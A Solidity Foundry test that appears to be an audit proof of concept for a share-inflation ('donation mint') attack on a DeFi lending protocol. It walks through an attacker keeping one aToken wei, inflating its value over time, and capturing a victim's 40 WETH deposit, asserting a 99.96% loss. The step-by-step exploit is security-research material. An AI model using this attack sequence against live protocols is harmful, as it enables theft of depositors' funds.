// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;
import "./BaseC.sol";

/// Chain probe on F-01 (A-01) + time: A-01 stays inside the no-cap small-market regime (<= 2^60 wei, ~1.15 WETH)
/// so it fits in one transaction. With time passing (ETWAP catches up, ordinary updateState calls), the same
/// zero-aToken "donation" mints keep doubling the value of the single aToken wei far beyond the no-cap regime,
/// so a victim deposit of tens of WETH is captured. Same root cause as A-01 (no new claim): severity evidence.
/// Mocked: Chainlink aggregator feed, plain ERC20s. Protocol contracts real.
contract InflationTimeC is BaseC {
    function setUp() public { _deploy(30, 8000, 1.2e18, 365 days, 18, 6, 3000e8); }

    function test_F01_timeScaledInflation_capturesLargeDeposit() public {
        uint256 eveStart = base.balanceOf(eve);
        _tick(12);
        // A-01 setup: keep 1 wei of aToken, no zTokens
        (uint256 a0, uint256 z0) = _mint(eve, 1e18);
        _redeem(eve, a0 - 1, z0);
        assertEq(aTok.totalSupply(), 1);
        _swap(eve, AssetType.BASE, AssetType.DEBT, 1e12, true);
        // donation mints, waiting for the ETWAP between rounds once above the no-cap regime
        uint256 rounds;
        while (_baseSupply() < 60e18) {
            if (_baseSupply() > (uint256(1) << 60)) {
                for (uint256 i; i < 6; i++) { _tick(30 minutes); _update(); }
            }
            (uint256 a, ) = _mint(eve, (_baseSupply() * 9) / 10);
            assertEq(a, 0, "donation mint returns 0 aTokens");
            rounds++;
        }
        emit log_named_uint("donation rounds", rounds);
        emit log_named_uint("market base after inflation", _baseSupply());
        emit log_named_uint("hours elapsed (approx)", (block.timestamp - 1_700_000_012) / 1 hours);
        assertEq(aTok.totalSupply(), 1);
        assertGt(_baseSupply(), uint256(1) << 60, "far beyond the no-cap regime");

        // victim deposits 40 WETH with default zero slippage limits
        for (uint256 i; i < 6; i++) { _tick(30 minutes); _update(); }
        uint256 aliceStart = base.balanceOf(alice);
        (uint256 va, uint256 vz) = _mint(alice, 40e18);
        assertEq(va, 0, "victim receives 0 aTokens");
        _tick(1 hours);
        _redeem(alice, 0, vz);
        uint256 victimLoss = aliceStart - base.balanceOf(alice);
        emit log_named_uint("victim deposit", 40e18);
        emit log_named_uint("victim loss", victimLoss);

        // attacker exits: its zTokens, then the single aToken wei (full redeem, no cap)
        _redeem(eve, 0, zTok.balanceOf(eve));
        _redeem(eve, 1, 0);
        int256 evePnl = int256(base.balanceOf(eve)) - int256(eveStart);
        emit log_named_int("attacker PnL", evePnl);
        assertGt(victimLoss, 39e18, "victim loses > 97% of a 40 WETH deposit");
        assertGt(evePnl, 38e18, "attacker captures it");
        // harm in numbers (step 05b): alice (victim) loses exactly this much WETH, eve (attacker) gains exactly the same
        assertEq(victimLoss, 39987090358463992950, "alice loses 39.987090358463992950 WETH of her 40 WETH deposit");
        assertEq(evePnl, int256(victimLoss), "eve's net gain equals alice's loss, wei for wei");
        assertEq(victimLoss * 10_000 / 40e18, 9996, "loss = 99.96% (9996 bps) of alice's deposit");
    }
}
